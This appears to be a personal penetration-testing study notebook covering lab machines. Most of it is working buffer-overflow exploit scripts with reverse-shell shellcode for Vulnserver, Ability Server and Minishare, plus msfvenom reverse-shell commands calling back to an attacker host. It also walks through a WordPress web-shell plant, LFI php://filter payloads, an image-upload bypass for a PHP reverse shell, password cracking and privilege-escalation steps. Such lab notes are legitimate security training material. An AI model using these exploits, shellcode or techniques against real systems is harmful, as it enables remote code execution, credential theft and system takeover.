"\x5c\x5f\xdf\x7e\xc6\x14\x47\x5a\xf6\xf9\x1e\x29\xf4\xb6\x55"
"\x75\x19\x48\xb9\x0e\x25\xc1\x3c\xc0\xaf\x91\x1a\xc4\xf4\x42"
"\x02\x5d\x51\x24\x3b\xbd\x3a\x99\x99\xb6\xd7\xce\x93\x95\xbf"
"\x23\x9e\x25\x40\x2c\xa9\x56\x72\xf3\x01\xf0\x3e\x7c\x8c\x07"
"\x40\x57\x68\x97\xbf\x58\x89\xbe\x7b\x0c\xd9\xa8\xaa\x2d\xb2"
"\x28\x52\xf8\x15\x78\xfc\x53\xd6\x28\xbc\x03\xbe\x22\x33\x7b"
"\xde\x4d\x99\x14\x75\xb4\x4a\xdb\x22\xd8\x0c\xb3\x30\x24\x10"
"\xff\xbc\xc2\x78\xef\xe8\x5d\x15\x96\xb0\x15\x84\x57\x6f\x50"
"\x86\xdc\x9c\xa5\x49\x15\xe8\xb5\x3e\xd5\xa7\xe7\xe9\xea\x1d"
"\x8f\x76\x78\xfa\x4f\xf0\x61\x55\x18\x55\x57\xac\xcc\x4b\xce"
"\x06\xf2\x91\x96\x61\xb6\x4d\x6b\x6f\x37\x03\xd7\x4b\x27\xdd"
"\xd8\xd7\x13\xb1\x8e\x81\xcd\x77\x79\x60\xa7\x21\xd6\x2a\x2f"
"\xb7\x14\xed\x29\xb8\x70\x9b\xd5\x09\x2d\xda\xea\xa6\xb9\xea"
"\x93\xda\x59\x14\x4e\x5f\x79\xf7\x5a\xaa\x12\xae\x0f\x17\x7f"
"\x51\xfa\x54\x86\xd2\x0e\x25\x7d\xca\x7b\x20\x39\x4c\x90\x58"
"\x52\x39\x96\xcf\x53\x68")


buffer = "TRUN /.:/" + "A" * 2003 + "\xaf\x11\x50\x62" + "\x90" * 30 +
shellcode


#buffer = "TRUN /.:/" + "A" * 2003 + "B" * 4 + "C" * 1993

expl = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
expl.connect((host, port))
expl.send(buffer)
expl.close()



//ref commands used

## Page 479

/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 4000

"\x00"



msfvenom -p windows/shell_reverse_tcp LHOST=192.168.110.134
LPORT=443 EXITFUNC=thread -f c –e x86/shikata_ga_nai -b "\x00"




MR Robots
Saturday, June 2, 2018
9:00 PM


It is running on wordpress 4.3.16

http://192.168.110.139/wp-links-opml.php

Username : elliot
password : ER28-0652

The use of the robots relieved a dictionary that contain a wordlist which was
used against the login page of the WP-admin. The login page cracked after
about 4 hours :

The use of the plugins to get shell did not work as the plugin was not
accessible.


The use of the templates to upload an c99.php , we cleared the "404.php" and
filled it with the code of the c99.php. Then accessed it via :
http://192.168.110.139/wp-content/themes/twentyfifteen/404.php?

## Page 480

The use of any ".php" can be used to give us a web shell back .


Editing the "conetent-link.php"

## Page 481

Accessing the PHP shell

## Page 482

Use a shell function to get a connection back.

//privilege escalation

total 16K
drwxr-xr-x 2 root root 4.0K Nov 13 2015 .
drwxr-xr-x 3 root root 4.0K Nov 13 2015 ..
-r-------- 1 robot robot 33 Nov 13 2015 key-2-of-3.txt
-rw-r--r-- 1 robot robot 39 Nov 13 2015 password.raw-md5
/home/robot>cat password.raw-md5

## Page 483

robot:c3fcd3d76192e4007dfb496cca67e13b
/home/robot>
/home/robot>cat key-2-of-3.txt
cat: key-2-of-3.txt: Permission denied
/home/robot>whoami
daemon
/home/robot>
/home/robot>


robot:c3fcd3d76192e4007dfb496cca67e13b
abcdefghijklmnopqrstuvwxyz

From <https://crackstation.net/>


Su robot
abcdefghijklmnopqrstuvwxyz

python -c 'import pty;pty.spawn("/bin/bash")'

Check the set suid, soon as you see nmap think privieldge esclation and how to
run it .
find / -perm -4000 -type f 2>/dev/null




C3fcd3d76192e4007dfb496cca67e13b


style.css

http://192.168.110.139/wp-content/themes/twentyfifteen/style.css


Thee key-1-of-3.txt in the secrets
The second one is the robots cred

## Page 484

Reference :

https://hackingnewideas.wordpress.com/2014/01/02/how-to-upload-shell-in-
wordpress-sites/

https://www.youtube.com/watch?v=Apw1E1Ipf5A&ab_channel=SabbirWss




Ability server
Tuesday, June 5, 2018
2:51 AM


      1. Fuzzed the application with the below script

    #!/usr/bin/python

    from socket import *
    import sys, struct, os, time

    host = "10.10.10.73"
    port = 21

    s = socket(AF_INET, SOCK_STREAM)
    s.connect((host, port))
    print s.recv(2000)
    time.sleep(2)

    buffer = "\x41" * 1500
    buffer += "\r\n"

    print "[+] length: %d" % (len(buffer))

    s.send('USER ftp\r\n')
    print s.recv(2000)
    s.send('PASS ftp\r\n')
    print s.recv(2000)
    s.send('APPE '+buffer)
    print s.recv(2000)

## Page 485

print "[+] Evil sent!"

s.close()

From <https://rootisthelimit.com/first-buffer-overflow/>

// then got the offset of 1500 which then ran the below

#!/usr/bin/python

from socket import *
import sys, struct, os, time

host = "192.168.110.138"
port = 21

s = socket(AF_INET, SOCK_STREAM)
s.connect((host, port))
print s.recv(2000)
time.sleep(2)


buffer =
"Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8
Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad
8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8
Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7A
h8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0
Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1
Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An
9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap
8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar
8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9
Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8A
v9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax
7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7
Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7
Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7
Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8
Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8

## Page 486

Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj6Bj7Bj8Bj9Bk0Bk1B
k2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9Bm0Bm1Bm2B
m3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn8Bn9Bo0Bo
1Bo2Bo3Bo4Bo5Bo6Bo7Bo8Bo9Bp0Bp1Bp2Bp3Bp4Bp5Bp6Bp7Bp8Bp9Bq0
Bq1Bq2Bq3Bq4Bq5Bq6Bq7Bq8Bq9Br0Br1Br2Br3Br4Br5Br6Br7Br8Br9Bs0Bs
1Bs2Bs3Bs4Bs5Bs6Bs7Bs8Bs9Bt0Bt1Bt2Bt3Bt4Bt5Bt6Bt7Bt8Bt9Bu0Bu1Bu2
Bu3Bu4Bu5Bu6Bu7Bu8Bu9Bv0Bv1Bv2Bv3Bv4Bv5Bv6Bv7Bv8Bv9Bw0Bw1Bw
2Bw3Bw4Bw5Bw6Bw7Bw8Bw9Bx0Bx1Bx2Bx3Bx4Bx5Bx6Bx7Bx8Bx9"

buffer += "\r\n"

print "[+] length: %d" % (len(buffer))

s.send('USER ftp\r\n')
print s.recv(2000)
s.send('PASS ftp\r\n')
print s.recv(2000)
s.send('APPE '+buffer)
print s.recv(2000)
print "[+] Evil sent!"

s.close()



Then after that we knew that offset was

root@kali:~/Documents/abilityserver# /usr/share/metasploit-
framework/tools/exploit/pattern_offset.rb -q 67423167
[*] Exact match at offset 964
root@kali:~/Documents/abilityserver#


964 just before the EIP then + 4 byes it worked perfectly ,

NOTE : KEEP THE BUFFER SIZE THE SAME , SO 1500


DETECTED THE bad characters which " "\x11" and "\x00" --- > as default
for some reason lol

## Page 487

Next time include : "\xff"

Found the JMP ESP with the bad characters then used the DLL that had
everything as "FALSE"


73E32ECF FFE4           JMP ESP

"\xcf\x2e\xe3\x73"

//created shell code

 msfvenom -p windows/shell_reverse_tcp LHOST=192.168.110.141
LPORT=443 EXITFUNC=thread -f c –e x86/shikata_ga_nai -b "\x00\x11"


// you can see that the total of 1500 has been kept.. 964 + 4 + 181 + 351 =
1,500

## Page 488

//text version


#!/usr/bin/python

from socket import *
import sys, struct, os, time

host = "192.168.110.138"
port = 21

s = socket(AF_INET, SOCK_STREAM)
s.connect((host, port))
print s.recv(2000)
time.sleep(2)

shellcode = (
"\xdb\xdd\xd9\x74\x24\xf4\x58\xbf\xb1\x6e\x9e\x7e\x2b\xc9\xb1"
"\x52\x83\xe8\xfc\x31\x78\x13\x03\xc9\x7d\x7c\x8b\xd5\x6a\x02"
"\x74\x25\x6b\x63\xfc\xc0\x5a\xa3\x9a\x81\xcd\x13\xe8\xc7\xe1"
"\xd8\xbc\xf3\x72\xac\x68\xf4\x33\x1b\x4f\x3b\xc3\x30\xb3\x5a"
"\x47\x4b\xe0\xbc\x76\x84\xf5\xbd\xbf\xf9\xf4\xef\x68\x75\xaa"
"\x1f\x1c\xc3\x77\x94\x6e\xc5\xff\x49\x26\xe4\x2e\xdc\x3c\xbf"
"\xf0\xdf\x91\xcb\xb8\xc7\xf6\xf6\x73\x7c\xcc\x8d\x85\x54\x1c"
"\x6d\x29\x99\x90\x9c\x33\xde\x17\x7f\x46\x16\x64\x02\x51\xed"
"\x16\xd8\xd4\xf5\xb1\xab\x4f\xd1\x40\x7f\x09\x92\x4f\x34\x5d"
"\xfc\x53\xcb\xb2\x77\x6f\x40\x35\x57\xf9\x12\x12\x73\xa1\xc1"
"\x3b\x22\x0f\xa7\x44\x34\xf0\x18\xe1\x3f\x1d\x4c\x98\x62\x4a"
"\xa1\x91\x9c\x8a\xad\xa2\xef\xb8\x72\x19\x67\xf1\xfb\x87\x70"
"\xf6\xd1\x70\xee\x09\xda\x80\x27\xce\x8e\xd0\x5f\xe7\xae\xba"
"\x9f\x08\x7b\x6c\xcf\xa6\xd4\xcd\xbf\x06\x85\xa5\xd5\x88\xfa"
"\xd6\xd6\x42\x93\x7d\x2d\x05\x5c\x29\x43\x58\x34\x28\x9b\x63"
"\x7e\xa5\x7d\x09\x90\xe0\xd6\xa6\x09\xa9\xac\x57\xd5\x67\xc9"
"\x58\x5d\x84\x2e\x16\x96\xe1\x3c\xcf\x56\xbc\x1e\x46\x68\x6a"
"\x36\x04\xfb\xf1\xc6\x43\xe0\xad\x91\x04\xd6\xa7\x77\xb9\x41"
"\x1e\x65\x40\x17\x59\x2d\x9f\xe4\x64\xac\x52\x50\x43\xbe\xaa"
"\x59\xcf\xea\x62\x0c\x99\x44\xc5\xe6\x6b\x3e\x9f\x55\x22\xd6"
"\x66\x96\xf5\xa0\x66\xf3\x83\x4c\xd6\xaa\xd5\x73\xd7\x3a\xd2"
"\x0c\x05\xdb\x1d\xc7\x8d\xfb\xff\xcd\xfb\x93\x59\x84\x41\xfe"

## Page 489

"\x59\x73\x85\x07\xda\x71\x76\xfc\xc2\xf0\x73\xb8\x44\xe9\x09"
    "\xd1\x20\x0d\xbd\xd2\x60")


    buffer = "A" * 964 + "\xcf\x2e\xe3\x73" + "\x90" * 181 + shellcode

    buffer += "\r\n"

    print "[+] length: %d" % (len(buffer))

    s.send('USER ftp\r\n')
    print s.recv(2000)
    s.send('PASS ftp\r\n')
    print s.recv(2000)
    s.send('APPE '+buffer)
    print s.recv(2000)
    print "[+] Evil sent!"

    s.close()



Check the github for
justin Stevens


Using mona



Minishare
Thursday, June 7, 2018
12:43 AM


#!/usr/bin/python
import socket

target_address="192.168.110.138"

target_port=80

## Page 490

buffer = "GET " + "A" * 2220 + " HTTP/1.1\r\n\r\n"

sock=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
connect=sock.connect((target_address,target_port))
sock.send(buffer)
sock.close()



The application crashes at 2220, --> so this is our number of bytes to fill up!

//created pattern create :


/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 2220


//Then we create a pattern

/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 36684335

1787 -- > EIP

//fuzzy to the EIP pointer and also
#!/usr/bin/python
import socket

target_address="192.168.110.138"

target_port=80

buffer = "GET " + "A" * 1787 + "B" * 4 + "C" * 429 +" HTTP/1.1\r\n\r\n"

sock=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
connect=sock.connect((target_address,target_port))
sock.send(buffer)
sock.close()

## Page 491

//bad charc is after the EIP over write remember that!
/ the bad character here is "\x0d" "\x00" "\xff"



#!/usr/bin/python
import socket

target_address="192.168.110.138"

target_port=80


badchar = (
"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0e\x0f\x10"
"\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
"\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30"
"\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40"
"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50"
"\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60"
"\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70"
"\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80"
"\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90"
"\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0"
"\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0"
"\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0"
"\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0"
"\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0"
"\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0"
"\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff" )

buffer = "GET " + "A" * 1787 + "B" * 4 + badchar +" HTTP/1.1\r\n\r\n"

sock=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
connect=sock.connect((target_address,target_port))
sock.send(buffer)
sock.close()


//time to find the JMP esp using mona

## Page 492

// !mona jmp -r esp –cpb '\x00\x0a\x0d


//shell code + 351 bytes

msfvenom -p windows/shell_reverse_tcp LHOST=192.168.110.142 LPORT=443
EXITFUNC=thread -f c –e x86/shikata_ga_nai -b "\x00\x0d\xff"


//do the MATHS = 1787 + 4 + 351 = 2142
2142 - 2220 = 78
So we pad it with 78 * "\x90 "

But in real we used "20" to padd and it worked! -->>> test this out first!

Update : Tested and it worked with 78 pad



#!/usr/bin/python
import socket

target_address="192.168.110.138"

target_port=80

shellcode = (
"\xda\xdd\xd9\x74\x24\xf4\x58\x29\xc9\xb1\x52\xbb\xda\xa1\x6b"
"\x04\x31\x58\x17\x83\xe8\xfc\x03\x82\xb2\x89\xf1\xce\x5d\xcf"
"\xfa\x2e\x9e\xb0\x73\xcb\xaf\xf0\xe0\x98\x80\xc0\x63\xcc\x2c"
"\xaa\x26\xe4\xa7\xde\xee\x0b\x0f\x54\xc9\x22\x90\xc5\x29\x25"
"\x12\x14\x7e\x85\x2b\xd7\x73\xc4\x6c\x0a\x79\x94\x25\x40\x2c"
"\x08\x41\x1c\xed\xa3\x19\xb0\x75\x50\xe9\xb3\x54\xc7\x61\xea"
"\x76\xe6\xa6\x86\x3e\xf0\xab\xa3\x89\x8b\x18\x5f\x08\x5d\x51"
"\xa0\xa7\xa0\x5d\x53\xb9\xe5\x5a\x8c\xcc\x1f\x99\x31\xd7\xe4"
"\xe3\xed\x52\xfe\x44\x65\xc4\xda\x75\xaa\x93\xa9\x7a\x07\xd7"
"\xf5\x9e\x96\x34\x8e\x9b\x13\xbb\x40\x2a\x67\x98\x44\x76\x33"
"\x81\xdd\xd2\x92\xbe\x3d\xbd\x4b\x1b\x36\x50\x9f\x16\x15\x3d"
"\x6c\x1b\xa5\xbd\xfa\x2c\xd6\x8f\xa5\x86\x70\xbc\x2e\x01\x87"

## Page 493

"\xc3\x04\xf5\x17\x3a\xa7\x06\x3e\xf9\xf3\x56\x28\x28\x7c\x3d"
"\xa8\xd5\xa9\x92\xf8\x79\x02\x53\xa8\x39\xf2\x3b\xa2\xb5\x2d"
"\x5b\xcd\x1f\x46\xf6\x34\xc8\xa9\xaf\x58\x86\x42\xb2\xa4\x97"
"\x29\x3b\x42\xfd\x5d\x6a\xdd\x6a\xc7\x37\x95\x0b\x08\xe2\xd0"
"\x0c\x82\x01\x25\xc2\x63\x6f\x35\xb3\x83\x3a\x67\x12\x9b\x90"
"\x0f\xf8\x0e\x7f\xcf\x77\x33\x28\x98\xd0\x85\x21\x4c\xcd\xbc"
"\x9b\x72\x0c\x58\xe3\x36\xcb\x99\xea\xb7\x9e\xa6\xc8\xa7\x66"
"\x26\x55\x93\x36\x71\x03\x4d\xf1\x2b\xe5\x27\xab\x80\xaf\xaf"
"\x2a\xeb\x6f\xa9\x32\x26\x06\x55\x82\x9f\x5f\x6a\x2b\x48\x68"
"\x13\x51\xe8\x97\xce\xd1\x08\x7a\xda\x2f\xa1\x23\x8f\x8d\xac"
"\xd3\x7a\xd1\xc8\x57\x8e\xaa\x2e\x47\xfb\xaf\x6b\xcf\x10\xc2"
"\xe4\xba\x16\x71\x04\xef")

buffer = "GET " + "A" * 1787 + "\x7b\x46\x86\x7c" + "\x90" * 20 + shellcode + "
HTTP/1.1\r\n\r\n"

sock=socket.socket(socket.AF_INET, socket.SOCK_STREAM)
connect=sock.connect((target_address,target_port))
sock.send(buffer)
sock.close()


// update: the use of the 78 pad worked as well , we trying to fill out 2220
1787 + 4 + 78 + 351 = 2220

## Page 494

Pwnlab_init
Thursday, June 7, 2018
11:42 PM


The LFI exist within the website which can be used pull info from it.

The URL :
http://192.168.110.143/?page=upload

The use of the basic LFI does not work here as the results reply back nothing.




The use of the LFI filtering has worked, I have tried the use of the php://file
also but does not proven to be less effective. The php filter is used to read
source file page of the pages in base64 format. So we can see the source code
of the different pages on the website.

## Page 495

During dirb we managed to come across "config.php" page on the website
which did not respond back anything. WE used the filter to pull the
configuration across from it. The "config.php" is very well known as it is a php
configuration page details

index.php?page=php://filter/read=convert.base64-
encode/resource=config

## Page 496

Decoded version :

<?php
$server     = "localhost";
$username = "root";
$password = "H4u%QJ_H99";
$database = "Users";
?>




The use of the details above can be used to login to the MYSQL server

mysql -h 192.168.110.143 -u root -pH4u%QJ_H99 Users

After selecting the users table I was able to view the content of it.

## Page 497

kent | Sld6WHVCSkpOeQ== |
| mike | U0lmZHNURW42SQ== |
| kane | aVN2NVltMkdSbw==


They are base 64 decoded so after decoding :

kane    aVN2NVltMkdSbw==          iSv5Ym2GRo

## Page 498

mike     U0lmZHNURW42SQ==            SIfdsTEn6I
kent      Sld6WHVCSkpOeQ==           JWzXuBJJNy




After the login we can use the "_lang_" cookie parameter as LFI, this was found
in the "index" PHP which we used the LFI to check the config

The lang cookie is vuln we can inject in it using burp

<?php
//Multilingual. Not implemented yet.
//setcookie("lang","en.lang.php");
if (isset($_COOKIE['lang']))
{
       include("lang/".$_COOKIE['lang']);
}
// Not implemented yet.
?>
<html>
<head>
<title>PwnLab Intranet Image Hosting</title>
</head>
<body>
<center>
<img src="images/pwnlab.png"><br />
[ <a href="/">Home</a> ] [ <a href="?page=login">Login</a> ] [ <a
href="?page=upload">Upload</a> ]
<hr/><br/>
<?php
       if (isset($_GET['page']))
       {
              include($_GET['page'].".php");
       }
       else
       {
              echo "Use this server to upload and share image files inside the
              intranet";
       }

## Page 499

?>
</center>
</body>
</html>


The upload function enables us to upload only GIF ,JPG or png, also the
upload configuration page shows what file formats is accepted.
We use burp to intercept the traffic, we use upload "png" file which is really
reverse shell , but the traffic shows <php> so we need to add a GIF 98 at the
start of the php file



<?php
session_start();
if (!isset($_SESSION['user'])) { die('You must be log in.'); }
?>
<html>
       <body>
             <form action='' method='post' enctype='multipart/form-data'>
                  <input type='file' name='file' id='file' />
                  <input type='submit' name='submit' value='Upload'/>
             </form>
       </body>
</html>
<?php
if(isset($_POST['submit'])) {
       if ($_FILES['file']['error'] <= 0) {
             $filename = $_FILES['file']['name'];
             $filetype = $_FILES['file']['type'];
             $uploaddir = 'upload/';
             $file_ext = strrchr($filename, '.');
             $imageinfo = getimagesize($_FILES['file']['tmp_name']);
             $whitelist = array(".jpg",".jpeg",".gif",".png");

         if (!(in_array($file_ext, $whitelist))) {
                die('Not allowed extension, please upload images only.');
         }

## Page 500

if(strpos($filetype,'image') === false) {
               die('Error 001');
         }

         if($imageinfo['mime'] != 'image/gif' && $imageinfo['mime'] !=
         'image/jpeg' && $imageinfo['mime'] != 'image/jpg'&&
         $imageinfo['mime'] != 'image/png') {
              die('Error 002');
         }

         if(substr_count($filetype, '/')>1){
              die('Error 003');
         }

         $uploadfile = $uploaddir .
         md5(basename($_FILES['file']['name'])).$file_ext;

         if (move_uploaded_file($_FILES['file']['tmp_name'], $uploadfile)) {
               echo "<img src=\"".$uploadfile."\"><br />";
         } else {
               die('Error 4');
         }
     }
}

?>

## Page 501

When you inspect the page you see it is saved in /upload/ folder

// run the gif file using the cookie: lang=../upload/locationofthegif you
uploaded

## Page 502

///we have a shell!

//enumeration
//exploit to priv

So when looking we can see the mike account doesn't login , I can only login to
kane and kent,

Kane account as a file its in home directory called " msgmike" with permissions
and owned by mike. This is setuid bit set.
So we use string to see what it is doing, we can see it calls a "cat" command for
/home/mike/msg.txt .

We need to manipulate the PATH environment varible to point a different
"cat" pgramge ---- I need to learn how path enviroment worrks and how we
can use it to exploit stuff…



http://blog.safetechinnovations.com/challenges/pwnlabinit-walkthrough/

## Page 503

We can use "\!" after we login to execute system commands this is not a
remote attack this can be used as privilege escalation if the mysql is running as
"root"



Pwnos
Thursday, June 14, 2018
12:12 AM


So enumeration showed port 1000 and 80




Not shown: 995 closed ports
PORT STATE SERVICE VERSION
22/tcp open ssh          OpenSSH 4.6p1 Debian 5build1 (protocol 2.0)
| ssh-hostkey:
| 1024 e4:46:40:bf:e6:29:ac:c6:00:e2:b2:a3:e1:50:90:3c (DSA)
|_ 2048 10:cc:35:45:8e:f2:7a:a1:cc:db:a0:e8:bf:c7:73:3d (RSA)
80/tcp open http         Apache httpd 2.2.4 ((Ubuntu) PHP/5.2.3-1ubuntu6)
|_http-server-header: Apache/2.2.4 (Ubuntu) PHP/5.2.3-1ubuntu6
|_http-title: Site doesn't have a title (text/html).

139/tcp open netbios-ssn Samba smbd 3.X - 4.X (workgroup: MSHOME)

445/tcp open netbios-ssn Samba smbd 3.0.26a (workgroup: MSHOME)

10000/tcp open http        MiniServ 0.01 (Webmin httpd)

|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
MAC Address: 00:0C:29:5E:18:C9 (VMware)
Device type: general purpose
Running: Linux 2.6.X
OS CPE: cpe:/o:linux:linux_kernel:2.6.22
OS details: Linux 2.6.22 (embedded, ARM), Linux 2.6.22 - 2.6.23
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:

## Page 504

|_clock-skew: mean: 3s, deviation: 0s, median: 3s
|_nbstat: NetBIOS name: UBUNTUVM, NetBIOS user: <unknown>, NetBIOS
MAC: <unknown> (unknown)
| smb-os-discovery:
| OS: Unix (Samba 3.0.26a)
| Computer name: ubuntuvm
| NetBIOS computer name:
| Domain name: nsdlab
| FQDN: ubuntuvm.NSDLAB
|_ System time: 2018-06-12T15:59:04-05:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server doesn't support SMBv2 protocol

TRACEROUTE
HOP RTT ADDRESS
1 0.69 ms 192.168.110.144


The port 80 showed to be vuln to LFI :

 1. Stage one change connect=true to anything else "flase"

## Page 505

After trying different type of different LFI :

../../../etc

Then try the PHP LFI base64 ( this mainly works when there is a php wrapper)
https://aadityapurani.com/2015/09/18/read-php-files-using-lfi-base-64-
bypass/

## Page 506

http://192.168.110.144/index1.php?help=true&connect=php://filter/convert.
base64-encode/resource=/etc/passwd




Base 64 /etc/passwd




The use of the miniserv port 1000 is also vuln to LFI so we managed to pull
down the /etc/shadow
This was cracked and we got the Vmware password

Logged into SSH

After enumeration the machine was vulnerable to kernel exploit for

root@ubuntuvm:/root/keys# uname -a

## Page 507

Linux ubuntuvm 2.6.22-14-server #1 SMP Sun Oct 14 23:34:23 GMT 2007 i686
GNU/Linux
root@ubuntuvm:/root/keys#

## Page 508

fristileaks
Thursday, June 14, 2018
1:04 AM
The enumeration Nmap

So we can upload files to the http://192.168.144.150/fristi/upload.php

We can upload jpg by bypassing it using putting "GIF 98"

It will bypass it but it says it uploads it to the /upload folder

No other attacks vetectors

So using the /uploads

http://192.168.144.150/fristi/uploads/php-reverse-shell.php.jpg

We maanaged to upload a file using .jpg as format and send it up and get a
shell back

This really helped change the file format from .php to .php.jpg nothing else _--
> I will test this after rooting

https://th3mast3r.wordpress.com/2012/01/25/how-to-excuteacess-your-jpg-
shell/

After enumeration I used the dirtycow firefart exploit to get ain root --- will
update later




Kioptrix
Saturday, June 16, 2018
4:48 PM

## Page 509

Enumeration :




Note : ALWAYS ALWAYS read the source page first!! The source page shows a
redirection which was not enable and we need to manually use it!


The source page:

## Page 510

Following the redirection :

http://192.168.110.145/pChart2.1.3/examples/index.php


So the use of the pchart2.1.3 is vuln to multiple RCE exploits

http://192.168.110.145/pChart2.1.3/examples/index.php?Action=View&Script
=

// the use of log posing fails

It was used to detect the configuration file in the apache 22 on freebsd
http://192.168.110.145/pChart2.1.3/examples/index.php?Action=View&Script
=/../../../../../usr/local/etc/apache22/httpd.conf

Which shows to be using Mozilla 4 as user-agent for vritual host 8080
Which we cannot access earlier

## Page 511

CODE :

<IfModule ssl_module>
SSLRandomSeed startup builtin
SSLRandomSeed connect builtin
</IfModule>

SetEnvIf User-Agent ^Mozilla/4.0 Mozilla4_browser

<VirtualHost *:8080>
  DocumentRoot /usr/local/www/apache22/data2

<Directory "/usr/local/www/apache22/data2">
  Options Indexes FollowSymLinks
  AllowOverride All
  Order allow,deny
  Allow from env=Mozilla4_browser
</Directory>


The use of the burp we intercepted the traffic, the Mozilla 4.0 as user-agent

We get the phptax …. After googling the phptax is vulner

So using metasploit managed to get a shell back


The machine was rooted very easily after that as the machine was running
freebsd 9.0
Searching the searchsploit ;

## Page 512

SICkos
Monday, June 18, 2018
10:06 PM

## Page 513

IP : 192.168.110.145

Directory test shows lighttpd/1.4.28

Nmap :
PORT STATE SERVICE VERSION
22/tcp open ssh OpenSSH 5.9p1 Debian 5ubuntu1.8 (Ubuntu Linux; protocol
2.0)
| ssh-hostkey:
| 1024 66:8c:c0:f2:85:7c:6c:c0:f6:ab:7d:48:04:81:c2:d4 (DSA)
| 2048 ba:86:f5:ee:cc:83:df:a6:3f:fd:c1:34:bb:7e:62:ab (RSA)
|_ 256 a1:6c:fa:18:da:57:1d:33:2c:52:e4:ec:97:e2:9e:af (ECDSA)
80/tcp open http lighttpd 1.4.28
|_http-server-header: lighttpd/1.4.28
|_http-title: Site doesn't have a title (text/html).
MAC Address: 00:0C:29:1A:8D:72 (VMware)
Warning: OSScan results may be unreliable because we could not find at least
1 open and 1 closed port
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.10 - 4.8, Linux 3.2 - 4.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE
HOP RTT ADDRESS
1 0.44 ms 192.168.110.146

